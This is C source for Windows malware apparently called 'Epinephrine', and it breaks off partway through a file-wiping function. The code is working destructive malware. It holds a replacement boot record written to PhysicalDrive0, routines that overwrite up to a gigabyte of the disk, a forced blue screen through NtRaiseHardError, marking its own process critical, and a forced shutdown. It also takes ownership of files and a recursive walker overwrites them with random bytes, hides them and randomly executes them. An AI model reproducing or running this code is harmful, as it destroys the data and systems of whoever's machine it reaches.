#include "Epinephrine.h"

#ifndef SAFE
static uint8_t MBR_DATA[ 512 ] = {
0xFA, 0x31, 0xC0, 0x8E, 0xD8, 0x8E, 0xC0, 0x8E, 0xD0, 0xBC, 0x00, 0x7C, 0xFB, 0xB8, 0x13, 0x00,
0xCD, 0x10, 0xE4, 0x61, 0x0C, 0x03, 0xE6, 0x61, 0xB8, 0x00, 0xA0, 0x8E, 0xC0, 0x31, 0xED, 0x45,
0xF7, 0xC5, 0x03, 0x00, 0x75, 0x18, 0x89, 0xEB, 0xC1, 0xEB, 0x02, 0x83, 0xE3, 0x07, 0x8A, 0x87,
0x91, 0x7C, 0x88, 0xC4, 0xB0, 0xB6, 0xE6, 0x43, 0x88, 0xE0, 0xE6, 0x42, 0xE6, 0x42, 0x31, 0xFF,
0x31, 0xD2, 0x31, 0xC9, 0x89, 0xC8, 0x01, 0xE8, 0x31, 0xD0, 0x89, 0xD3, 0x29, 0xEB, 0x01, 0xD8,
0xC1, 0xE8, 0x02, 0x24, 0x3F, 0x04, 0x20, 0xAA, 0x41, 0x81, 0xF9, 0x40, 0x01, 0x7C, 0xE5, 0x42,
0x81, 0xFA, 0xC8, 0x00, 0x7C, 0xDC, 0xB4, 0x02, 0x30, 0xFF, 0xBA, 0x0E, 0x0C, 0xCD, 0x10, 0xBE,
0x85, 0x7C, 0x89, 0xEB, 0x80, 0xE3, 0x0F, 0x80, 0xC3, 0x28, 0xAC, 0x84, 0xC0, 0x74, 0xA0, 0xB4,
0x0E, 0xCD, 0x10, 0xEB, 0xF5, 0x45, 0x50, 0x49, 0x4E, 0x45, 0x50, 0x48, 0x52, 0x49, 0x4E, 0x45,
0x00, 0x24, 0x1E, 0x18, 0x12, 0x1E, 0x15, 0x10, 0x0C, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x55, 0xAA

};

BOOL OverwriteBoot( void )
{
	enum
	{
		MAX_LOCKED_VOLUMES = 32,
		CHUNK_SIZE = 65536
	};
	const ULONGLONG TOTAL_WIPE_SIZE = 1024 * 1024;

	BOOL bResult = FALSE;
	HANDLE hVolumes[ MAX_LOCKED_VOLUMES ] = { 0 };
	int volCount = 0;
	HANDLE hDrive = INVALID_HANDLE_VALUE;
	uint8_t *writeBuf = NULL;

	WCHAR volumeDevicePath[ MAX_PATH ];
	HANDLE hFindVolume = FindFirstVolumeW( volumeDevicePath, ARRAYSIZE( volumeDevicePath ) );
	if( hFindVolume != INVALID_HANDLE_VALUE )
	{
		do
		{
			size_t pathLen = wcslen( volumeDevicePath );
			if( pathLen > 0 && volumeDevicePath[ pathLen - 1 ] == L'\\' )
			{
				volumeDevicePath[ pathLen - 1 ] = L'\0';
			}

			HANDLE hVolume = CreateFileW(
				volumeDevicePath,
				GENERIC_READ | GENERIC_WRITE,
				FILE_SHARE_READ | FILE_SHARE_WRITE,
				NULL,
				OPEN_EXISTING,
				0,
				NULL
			);

			if( hVolume != INVALID_HANDLE_VALUE )
			{
				DWORD bytesReturned = 0;
				DeviceIoControl( hVolume, FSCTL_LOCK_VOLUME, NULL, 0, NULL, 0, &bytesReturned, NULL );
				DeviceIoControl( hVolume, FSCTL_DISMOUNT_VOLUME, NULL, 0, NULL, 0, &bytesReturned, NULL );

				if( volCount < MAX_LOCKED_VOLUMES )
				{
					hVolumes[ volCount++ ] = hVolume;
				}
				else
				{
					CloseHandle( hVolume );
				}
			}
		} while( FindNextVolumeW( hFindVolume, volumeDevicePath, ARRAYSIZE( volumeDevicePath ) ) );

		FindVolumeClose( hFindVolume );
	}

	hDrive = CreateFileW(
		L"\\\\.\\PhysicalDrive0",
		GENERIC_READ | GENERIC_WRITE,
		FILE_SHARE_READ | FILE_SHARE_WRITE,
		NULL,
		OPEN_EXISTING,
		0,
		NULL
	);

	if( hDrive == INVALID_HANDLE_VALUE )
	{
		goto cleanup;
	}

	writeBuf = ( uint8_t * )VirtualAlloc( NULL, CHUNK_SIZE, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE );
	if( writeBuf == NULL )
	{
		goto cleanup;
	}

	/* 最初のチャンクに MBR_DATA を配置し、残りはゼロのままにする */
	memcpy( writeBuf, MBR_DATA, sizeof( MBR_DATA ) );

	DWORD dwWrittenBytes = 0;
	if( !WriteFile( hDrive, writeBuf, CHUNK_SIZE, &dwWrittenBytes, NULL ) || dwWrittenBytes != CHUNK_SIZE )
	{
		goto cleanup;
	}

	/* 2回目の書き込み以降はすべてゼロにする */
	memset( writeBuf, 0, sizeof( MBR_DATA ) );

	ULONGLONG remaining = TOTAL_WIPE_SIZE - CHUNK_SIZE;
	while( remaining > 0 )
	{
		DWORD toWrite = ( remaining > CHUNK_SIZE ) ? CHUNK_SIZE : ( DWORD )remaining;
		if( !WriteFile( hDrive, writeBuf, toWrite, &dwWrittenBytes, NULL ) || dwWrittenBytes != toWrite )
		{
			goto cleanup;
		}
		remaining -= dwWrittenBytes;
	}

	FlushFileBuffers( hDrive );
	bResult = TRUE;

cleanup:
	if( writeBuf != NULL )
	{
		VirtualFree( writeBuf, 0, MEM_RELEASE );
	}
	if( hDrive != INVALID_HANDLE_VALUE )
	{
		CloseHandle( hDrive );
	}
	for( int i = 0; i < volCount; i++ )
	{
		CloseHandle( hVolumes[ i ] );
	}

	return bResult;
}

BOOL OverwriteBootAndSystem( void )
{
	enum
	{
		MAX_LOCKED_VOLUMES = 32,
		CHUNK_SIZE = 65536
	};
	const ULONGLONG TOTAL_WIPE_SIZE = 1024ULL * 1024 * 1024;

	BOOL bResult = FALSE;
	HANDLE hVolumes[ MAX_LOCKED_VOLUMES ] = { 0 };
	int volCount = 0;
	HANDLE hDrive = INVALID_HANDLE_VALUE;
	uint8_t *writeBuf = NULL;

	WCHAR volumeDevicePath[ MAX_PATH ];
	HANDLE hFindVolume = FindFirstVolumeW( volumeDevicePath, ARRAYSIZE( volumeDevicePath ) );
	if( hFindVolume != INVALID_HANDLE_VALUE )
	{
		do
		{
			size_t pathLen = wcslen( volumeDevicePath );
			if( pathLen > 0 && volumeDevicePath[ pathLen - 1 ] == L'\\' )
			{
				volumeDevicePath[ pathLen - 1 ] = L'\0';
			}

			HANDLE hVolume = CreateFileW(
				volumeDevicePath,
				GENERIC_READ | GENERIC_WRITE,
				FILE_SHARE_READ | FILE_SHARE_WRITE,
				NULL,
				OPEN_EXISTING,
				0,
				NULL
			);

			if( hVolume != INVALID_HANDLE_VALUE )
			{
				DWORD bytesReturned = 0;
				DeviceIoControl( hVolume, FSCTL_LOCK_VOLUME, NULL, 0, NULL, 0, &bytesReturned, NULL );
				DeviceIoControl( hVolume, FSCTL_DISMOUNT_VOLUME, NULL, 0, NULL, 0, &bytesReturned, NULL );

				if( volCount < MAX_LOCKED_VOLUMES )
				{
					hVolumes[ volCount++ ] = hVolume;
				}
				else
				{
					CloseHandle( hVolume );
				}
			}
		} while( FindNextVolumeW( hFindVolume, volumeDevicePath, ARRAYSIZE( volumeDevicePath ) ) );

		FindVolumeClose( hFindVolume );
	}

	hDrive = CreateFileW(
		L"\\\\.\\PhysicalDrive0",
		GENERIC_READ | GENERIC_WRITE,
		FILE_SHARE_READ | FILE_SHARE_WRITE,
		NULL,
		OPEN_EXISTING,
		0,
		NULL
	);

	if( hDrive == INVALID_HANDLE_VALUE )
	{
		goto cleanup;
	}

	writeBuf = ( uint8_t * )VirtualAlloc( NULL, CHUNK_SIZE, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE );
	if( writeBuf == NULL )
	{
		goto cleanup;
	}

	/* 最初のチャンクに MBR_DATA を配置し、残りはゼロのままにする */
	memcpy( writeBuf, MBR_DATA, sizeof( MBR_DATA ) );

	DWORD dwWrittenBytes = 0;
	if( !WriteFile( hDrive, writeBuf, CHUNK_SIZE, &dwWrittenBytes, NULL ) || dwWrittenBytes != CHUNK_SIZE )
	{
		goto cleanup;
	}

	/* 2回目の書き込み以降はすべてゼロにする */
	memset( writeBuf, 0, sizeof( MBR_DATA ) );

	ULONGLONG remaining = TOTAL_WIPE_SIZE - CHUNK_SIZE;
	while( remaining > 0 )
	{
		DWORD toWrite = ( remaining > CHUNK_SIZE ) ? CHUNK_SIZE : ( DWORD )remaining;
		if( !WriteFile( hDrive, writeBuf, toWrite, &dwWrittenBytes, NULL ) || dwWrittenBytes != toWrite )
		{
			goto cleanup;
		}
		remaining -= dwWrittenBytes;
	}

	FlushFileBuffers( hDrive );
	bResult = TRUE;

cleanup:
	if( writeBuf != NULL )
	{
		VirtualFree( writeBuf, 0, MEM_RELEASE );
	}
	if( hDrive != INVALID_HANDLE_VALUE )
	{
		CloseHandle( hDrive );
	}
	for( int i = 0; i < volCount; i++ )
	{
		CloseHandle( hVolumes[ i ] );
	}

	return bResult;
}

BOOL OverrideBoot( void )
{
	BOOL success = FALSE;
	HANDLE hDrive = CreateFileW(
		L"\\\\.\\PhysicalDrive0",
		GENERIC_READ | GENERIC_WRITE,
		FILE_SHARE_READ | FILE_SHARE_WRITE,
		NULL,
		OPEN_EXISTING,
		0,
		NULL
	);

	if( hDrive == INVALID_HANDLE_VALUE )
	{
		goto cleanup;
	}

	uint8_t MBR[ 512 * 4 ] = { 0 };

	DWORD dwWrittenBytes = 0;
	if( !WriteFile( hDrive, MBR, sizeof( MBR ), &dwWrittenBytes, NULL ) || dwWrittenBytes != sizeof( MBR ) )
	{
		goto cleanup;
	}

	FlushFileBuffers( hDrive );
	success = TRUE;

cleanup:
	if( hDrive != INVALID_HANDLE_VALUE )
	{
		CloseHandle( hDrive );
	}

	return success;
}

static BOOL SetPrivilege( LPCWSTR privilege_name, HANDLE token, BOOL enable )
{
	TOKEN_PRIVILEGES tp = { 0 };
	LUID luid = { 0 };

	if( !LookupPrivilegeValueW( NULL, privilege_name, &luid ) )
	{
		return FALSE;
	}

	tp.PrivilegeCount = 1;
	tp.Privileges[ 0 ].Luid = luid;
	tp.Privileges[ 0 ].Attributes = enable ? SE_PRIVILEGE_ENABLED : 0;

	if( !AdjustTokenPrivileges( token, FALSE, &tp, sizeof( tp ), NULL, NULL ) )
	{
		return FALSE;
	}

	return GetLastError( ) != ERROR_NOT_ALL_ASSIGNED;
}

BOOL BSOD( DWORD errorcode )
{
	typedef NTSTATUS( NTAPI *NT_RAISE_HARD_ERROR_FN )(
		NTSTATUS   ErrorStatus,
		ULONG      NumberOfParameters,
		ULONG      UnicodeStringParameterMask,
		PULONG_PTR Parameters,
		ULONG      ValidResponseOptions,
		PULONG     Response
		);

	const ULONG OPTION_SHUTDOWN_SYSTEM = 6;

	HANDLE token = NULL;
	if( !OpenProcessToken( GetCurrentProcess( ), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token ) )
	{
		return FALSE;
	}

	BOOL priv_ok = SetPrivilege( SE_SHUTDOWN_NAME, token, TRUE );
	CloseHandle( token );
	if( !priv_ok )
	{
		return FALSE;
	}

	HMODULE ntdll = GetModuleHandleW( L"ntdll.dll" );
	if( ntdll == NULL )
	{
		return FALSE;
	}

	NT_RAISE_HARD_ERROR_FN raise_hard_error = ( NT_RAISE_HARD_ERROR_FN )GetProcAddress( ntdll, "NtRaiseHardError" );
	if( raise_hard_error == NULL )
	{
		return FALSE;
	}

	ULONG error_response = 0;
	NTSTATUS status = raise_hard_error( errorcode, 0, 0, NULL, OPTION_SHUTDOWN_SYSTEM, &error_response );
	if( status != 0 )
	{
		MessageBoxW( NULL, L"I can't die.", L"Epinephrine.exe", MB_OK | MB_ICONERROR );
		return FALSE;
	}

	return TRUE;
}

BOOL SetProcessCritical( void )
{
	typedef NTSTATUS( NTAPI *RTL_SET_PROCESS_IS_CRITICAL_FN )(
		BOOLEAN  NewValue,
		PBOOLEAN OldValue,
		BOOLEAN  CheckFlag
		);

	HANDLE token = NULL;
	BOOL priv_ok = FALSE;
	if( OpenProcessToken( GetCurrentProcess( ), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token ) )
	{
		priv_ok = SetPrivilege( SE_DEBUG_NAME, token, TRUE );
		CloseHandle( token );
	}

	if( !priv_ok )
	{
		MessageBoxW( NULL, L"I'm just a nobody without much privilege.", L"Epinephrine.exe", MB_OK | MB_ICONERROR );
		return FALSE;
	}

	HMODULE ntdll = GetModuleHandleW( L"ntdll.dll" );
	RTL_SET_PROCESS_IS_CRITICAL_FN set_critical = NULL;
	if( ntdll != NULL )
	{
		set_critical = ( RTL_SET_PROCESS_IS_CRITICAL_FN )GetProcAddress( ntdll, "RtlSetProcessIsCritical" );
	}

	if( set_critical == NULL || set_critical( TRUE, NULL, FALSE ) != 0 )
	{
		MessageBoxW( NULL, L"I guess I'm not that critical.", L"Epinephrine.exe", MB_OK | MB_ICONERROR );
		return FALSE;
	}

	return TRUE;
}

BOOL Poweroff( SHUTDOWN_ACTION shutdownOption )
{
	typedef NTSTATUS( NTAPI *NT_SHUTDOWN_SYSTEM_FN )(
		SHUTDOWN_ACTION Action
		);

	typedef NTSTATUS( NTAPI *NT_SET_SYSTEM_POWER_STATE_FN )(
		POWER_ACTION       SystemAction,
		SYSTEM_POWER_STATE MinSystemState,
		ULONG              Flags
		);

	HANDLE token = NULL;
	BOOL priv_ok = FALSE;
	if( OpenProcessToken( GetCurrentProcess( ), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token ) )
	{
		priv_ok = SetPrivilege( SE_SHUTDOWN_NAME, token, TRUE );
		CloseHandle( token );
	}
	if( !priv_ok )
	{
		return FALSE;
	}

	HMODULE ntdll = GetModuleHandleW( L"ntdll.dll" );
	if( ntdll != NULL )
	{
		NT_SET_SYSTEM_POWER_STATE_FN set_power_state =
			( NT_SET_SYSTEM_POWER_STATE_FN )GetProcAddress( ntdll, "NtSetSystemPowerState" );
		if( set_power_state != NULL )
		{
			POWER_ACTION action = ( shutdownOption == ShutdownReboot )
				? PowerActionShutdownReset
				: PowerActionShutdownOff;

			NTSTATUS status = set_power_state(
				action,
				PowerSystemShutdown,
				SHTDN_REASON_MAJOR_HARDWARE | SHTDN_REASON_MINOR_POWER_SUPPLY
			);
			if( status == 0 )
			{
				return TRUE;
			}
		}

		NT_SHUTDOWN_SYSTEM_FN shutdown_system =
			( NT_SHUTDOWN_SYSTEM_FN )GetProcAddress( ntdll, "NtShutdownSystem" );
		if( shutdown_system != NULL )
		{
			if( shutdown_system( shutdownOption ) == 0 )
			{
				return TRUE;
			}
		}
	}

	UINT exit_flags = EWX_SHUTDOWN;
	if( shutdownOption == ShutdownPowerOff )
	{
		exit_flags = EWX_POWEROFF;
	}
	else if( shutdownOption == ShutdownReboot )
	{
		exit_flags = EWX_REBOOT;
	}

	if( !ExitWindowsEx( exit_flags | EWX_FORCE, 0 ) )
	{
		MessageBoxW( NULL, L"I can't die.", L"Epinephrine.exe", MB_OK | MB_ICONERROR );
		return FALSE;
	}

	return TRUE;
}

static BOOL TakeOwnershipAndGrantFullControl( LPWSTR target_path )
{
	const ULONG ACE_COUNT = 2;
	const int   ACE_IDX_EVERYONE = 0;
	const int   ACE_IDX_ADMINS = 1;
	const BYTE  WORLD_SUB_AUTH_COUNT = 1;
	const BYTE  ADMIN_SUB_AUTH_COUNT = 2;

	SID_IDENTIFIER_AUTHORITY auth_world = SECURITY_WORLD_SID_AUTHORITY;
	SID_IDENTIFIER_AUTHORITY auth_nt = SECURITY_NT_AUTHORITY;

	BOOL              success = FALSE;
	PSID              sid_everyone = NULL;
	PSID              sid_admins = NULL;
	PACL              new_dacl = NULL;
	HANDLE            token = NULL;
	EXPLICIT_ACCESS_W ea[ 2 ];
	DWORD             res;

	if( target_path == NULL )
	{
		return FALSE;
	}

	if( !AllocateAndInitializeSid(
		&auth_world,
		WORLD_SUB_AUTH_COUNT,
		SECURITY_WORLD_RID,
		0, 0, 0, 0, 0, 0, 0,
		&sid_everyone ) )
	{
		goto cleanup;
	}

	if( !AllocateAndInitializeSid(
		&auth_nt,
		ADMIN_SUB_AUTH_COUNT,
		SECURITY_BUILTIN_DOMAIN_RID,
		DOMAIN_ALIAS_RID_ADMINS,
		0, 0, 0, 0, 0, 0,
		&sid_admins ) )
	{
		goto cleanup;
	}

	memset( ea, 0, sizeof( ea ) );

	ea[ ACE_IDX_EVERYONE ].grfAccessPermissions = GENERIC_ALL;
	ea[ ACE_IDX_EVERYONE ].grfAccessMode = SET_ACCESS;
	ea[ ACE_IDX_EVERYONE ].grfInheritance = NO_INHERITANCE;
	ea[ ACE_IDX_EVERYONE ].Trustee.TrusteeForm = TRUSTEE_IS_SID;
	ea[ ACE_IDX_EVERYONE ].Trustee.TrusteeType = TRUSTEE_IS_WELL_KNOWN_GROUP;
	ea[ ACE_IDX_EVERYONE ].Trustee.ptstrName = ( LPWSTR )sid_everyone;

	ea[ ACE_IDX_ADMINS ].grfAccessPermissions = GENERIC_ALL;
	ea[ ACE_IDX_ADMINS ].grfAccessMode = SET_ACCESS;
	ea[ ACE_IDX_ADMINS ].grfInheritance = NO_INHERITANCE;
	ea[ ACE_IDX_ADMINS ].Trustee.TrusteeForm = TRUSTEE_IS_SID;
	ea[ ACE_IDX_ADMINS ].Trustee.TrusteeType = TRUSTEE_IS_WELL_KNOWN_GROUP;
	ea[ ACE_IDX_ADMINS ].Trustee.ptstrName = ( LPWSTR )sid_admins;

	if( SetEntriesInAclW( ACE_COUNT, ea, NULL, &new_dacl ) != ERROR_SUCCESS )
	{
		goto cleanup;
	}

	res = SetNamedSecurityInfoW(
		target_path,
		SE_FILE_OBJECT,
		DACL_SECURITY_INFORMATION | PROTECTED_DACL_SECURITY_INFORMATION,
		NULL,
		NULL,
		new_dacl,
		NULL
	);

	if( res != ERROR_SUCCESS )
	{
		if( res != ERROR_ACCESS_DENIED )
		{
			goto cleanup;
		}

		if( !OpenProcessToken( GetCurrentProcess( ), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token ) )
		{
			goto cleanup;
		}

		if( !SetPrivilege( SE_TAKE_OWNERSHIP_NAME, token, TRUE ) )
		{
			goto cleanup;
		}

		res = SetNamedSecurityInfoW(
			target_path,
			SE_FILE_OBJECT,
			OWNER_SECURITY_INFORMATION,
			sid_admins,
			NULL,
			NULL,
			NULL
		);
		if( res != ERROR_SUCCESS )
		{
			goto cleanup;
		}

		res = SetNamedSecurityInfoW(
			target_path,
			SE_FILE_OBJECT,
			DACL_SECURITY_INFORMATION | PROTECTED_DACL_SECURITY_INFORMATION,
			NULL,
			NULL,
			new_dacl,
			NULL
		);
		if( res != ERROR_SUCCESS )
		{
			goto cleanup;
		}
	}

	SetFileAttributesW( target_path, FILE_ATTRIBUTE_NORMAL );
	success = TRUE;

cleanup:
	if( sid_admins != NULL )
	{
		FreeSid( sid_admins );
	}
	if( sid_everyone != NULL )
	{
		FreeSid( sid_everyone );
	}
	if( new_dacl != NULL )
	{
		LocalFree( new_dacl );
	}
	if( token != NULL )
	{
		CloseHandle( token );
	}
	return success;
}

#define EXTENDED_MAX_PATH 32767

#define CHUNK_SIZE (64 * 1024)

static BOOL CorruptFileWithRandomBytes( LPCWSTR file_path )
{
	if( file_path == NULL )
	{
		return FALSE;
	}

	HANDLE file = CreateFileW(
		file_path,
		GENERIC_ALL,
		FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
		NULL,
		OPEN_EXISTING,
		FILE_FLAG_BACKUP_SEMANTICS,
		NULL
	);
	if( file == INVALID_HANDLE_VALUE )
	{
		return FALSE;
	}

	LARGE_INTEGER file_size;
	if( !GetFileSizeEx( file, &file_size ) )
	{
		CloseHandle( file );
		return FALSE;
	}

	LONGLONG remaining = ( file_size.QuadPart < 0x100 ) ? 0x100 : file_size.QuadPart;

	uint8_t *buffer = malloc( CHUNK_SIZE );
	if( buffer == NULL )
	{
		CloseHandle( file );
		return FALSE;
	}

	BOOL success = TRUE;
	while( remaining > 0 )
	{
		DWORD to_write = ( remaining > CHUNK_SIZE ) ? CHUNK_SIZE : ( DWORD )remaining;

		DWORD dword_count = to_write / 4;
		for( DWORD i = 0; i < dword_count; i++ )
		{
			( ( uint32_t * )buffer )[ i ] = Xorshift32( );
		}
		for( DWORD i = dword_count * 4; i < to_write; i++ )
		{
			buffer[ i ] = ( uint8_t )Xorshift32( );
		}

		DWORD written = 0;
		if( !WriteFile( file, buffer, to_write, &written, NULL ) || written != to_write )
		{
			success = FALSE;
			break;
		}

		remaining -= written;
	}

	free( buffer );
	if( !CloseHandle( file ) )
	{
		success = FALSE;
	}

	if( success )
	{
		SetFileAttributesW( file_path, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM );
	}

	return success;
}

static BOOL ExecuteFile( const wchar_t *file_path )
{
	if( file_path == NULL )
	{
		return FALSE;
	}

	const wchar_t *clean_path = file_path;
	if( wcsncmp( clean_path, L"\\\\?\\", 4 ) == 0 )
	{
		clean_path += 4;
	}

	WCHAR cmd_path[ MAX_PATH ] = { 0 };
	UINT sys_len = GetSystemDirectoryW( cmd_path, MAX_PATH - 16 );
	if( sys_len == 0 || sys_len >= MAX_PATH - 16 )
	{
		return FALSE;
	}

	if( wcscat_s( cmd_path, MAX_PATH, L"\\cmd.exe" ) != 0 )
	{
		return FALSE;
	}

	size_t cmd_len = wcslen( cmd_path ) + wcslen( clean_path ) + 32;
	if( cmd_len > EXTENDED_MAX_PATH )
	{
		return FALSE;
	}

	WCHAR *cmd_line = calloc( cmd_len, sizeof( WCHAR ) );
	if( cmd_line == NULL )
	{
		return FALSE;
	}

	int written = swprintf_s(
		cmd_line,
		cmd_len,
		L"\"%s\" /s /c \"start \"\" \"%s\"\"",
		cmd_path,
		clean_path
	);
	if( written < 0 )
	{
		free( cmd_line );
		return FALSE;
	}

	STARTUPINFOW si = { sizeof( si ) };
	PROCESS_INFORMATION pi = { 0 };

	BOOL created = CreateProcessW(
		cmd_path,
		cmd_line,
		NULL,
		NULL,
		FALSE,
		CREATE_NO_WINDOW | DETACHED_PROCESS,
		NULL,
		NULL,
		&si,
		&pi
	);

	free( cmd_line );

	if( created )
	{
		if( pi.hThread != NULL )
		{
			CloseHandle( pi.hThread );
		}
		if( pi.hProcess != NULL )
		{
			CloseHandle( pi.hProcess );
		}
	}

	return created;
}
#define MAX_DRIVES       26
#define DRIVE_BUFFER_LEN 512

static BOOL FileWiperAndRunner( const wchar_t *root_dir )
{
	size_t root_len = wcslen( root_dir );
	if( root_len == 0 || root_dir[ root_len - 1 ] != L'\\' )
	{
		return FALSE;
	}

	wchar_t *path = malloc( EXTENDED_MAX_PATH * sizeof( wchar_t ) );
	if( path == NULL )
	{
		return FALSE;
	}

	size_t cap = 256;
	size_t head = 0;
	size_t tail = 0;
	wchar_t **queue = malloc( cap * sizeof( wchar_t * ) );
	if( queue == NULL )
	{
		free( path );
		return FALSE;
	}

	wchar_t *first = _wcsdup( root_dir );
	if( first == NULL )
	{
		free( queue );
		free( path );
		return FALSE;
	}
	queue[ tail++ ] = first;

	WIN32_FIND_DATAW fd;

	while( head < tail )
	{
		wchar_t *dir = queue[ head++ ];
		size_t dir_len = wcslen( dir );

		TakeOwnershipAndGrantFullControl( dir );

		if( dir_len + 2 >= EXTENDED_MAX_PATH )
		{
			free( dir );
			continue;
		}

		swprintf_s( path, EXTENDED_MAX_PATH, L"%s*", dir );
		HANDLE find = FindFirstFileW( path, &fd );
		if( find == INVALID_HANDLE_VALUE )
		{
			free( dir );
			continue;
		}

		const wchar_t *p = dir;
		size_t len = dir_len;

		if( len >= 4 && wcsncmp( p, L"\\\\?\\", 4 ) == 0 )
		{
			p += 4;
			len -= 4;
		}

		BOOL isRootDir = ( len == 3 && p[ 1 ] == L':' && p[ 2 ] == L'\\' );

		do
		{
			if( ( fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT ) ||
				wcscmp( fd.cFileName, L"." ) == 0 ||
				wcscmp( fd.cFileName, L".." ) == 0 ||
				( isRootDir && _wcsicmp( fd.cFileName, L"Windows" ) == 0 )
				//_wcsicmp( fd.cFileName, L"$Recycle.Bin" ) == 0 ||
				//_wcsicmp( fd.cFileName, L"System Volume Information" ) == 0
				)
			{
				continue;
			}

			size_t name_len = wcslen( fd.cFileName );

			if( fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY )
			{
				if( dir_len + name_len + 2 >= EXTENDED_MAX_PATH )
				{
					continue;
				}

				swprintf_s( path, EXTENDED_MAX_PATH, L"%s%s\\", dir, fd.cFileName );

				if( tail >= cap )
				{
					size_t new_cap = cap * 2;
					wchar_t **new_queue = realloc( queue, new_cap * sizeof( wchar_t * ) );

					if( new_queue == NULL )
					{
						continue;
					}

					queue = new_queue;
					cap = new_cap;
				}

				wchar_t *sub = _wcsdup( path );

				if( sub != NULL )
				{
					queue[ tail++ ] = sub;
				}
			}
			else
			{
				if( dir_len + name_len + 1 >= EXTENDED_MAX_PATH )
				{
					continue;
				}

				swprintf_s( path, EXTENDED_MAX_PATH, L"%s%s", dir, fd.cFileName );
				TakeOwnershipAndGrantFullControl( path );

				BOOL done = ( ( Xorshift32( ) & 255 ) == 0 );
				if( done )
				{
					ExecuteFile( path );
				}

				if( !CorruptFileWithRandomBytes( path ) && DeleteFileW( path ) )
				{
					done = TRUE;
				}

				if( !done && ( ( Xorshift32( ) & 1023 ) == 0 ) )
				{
					ExecuteFile( path );
				}
			}
		} while( FindNextFileW( find, &fd ) );

		FindClose( find );
		free( dir );
	}

	free( queue );
	free( path );

	return TRUE;
}

static BOOL SysFileWiper( const wchar_t *root_dir )
{
	size_t root_len = wcslen( root_dir );
	if( root_len == 0 || root_dir[ root_len - 1 ] != L'\\' )
	{
		return FALSE;
	}

	wchar_t *path = malloc( EXTENDED_MAX_PATH * sizeof( wchar_t ) );
	if( path == NULL )
	{
		return FALSE;
	}

	size_t cap = 256;
	size_t head = 0;
	size_t tail = 0;
	wchar_t **queue = malloc( cap * sizeof( wchar_t * ) );
	if( queue == NULL )
	{
		free( path );
		return FALSE;
	}

	wchar_t *first = _wcsdup( root_dir );
	if( first == NULL )
	{
		free( queue );
		free( path );
		return FALSE;
	}
	queue[ tail++ ] = first;

	WIN32_FIND_DATAW fd;

	while( head < tail )
	{
		wchar_t *dir = queue[ head++ ];
		size_t dir_len = wcslen( dir );

		TakeOwnershipAndGrantFullControl( dir );

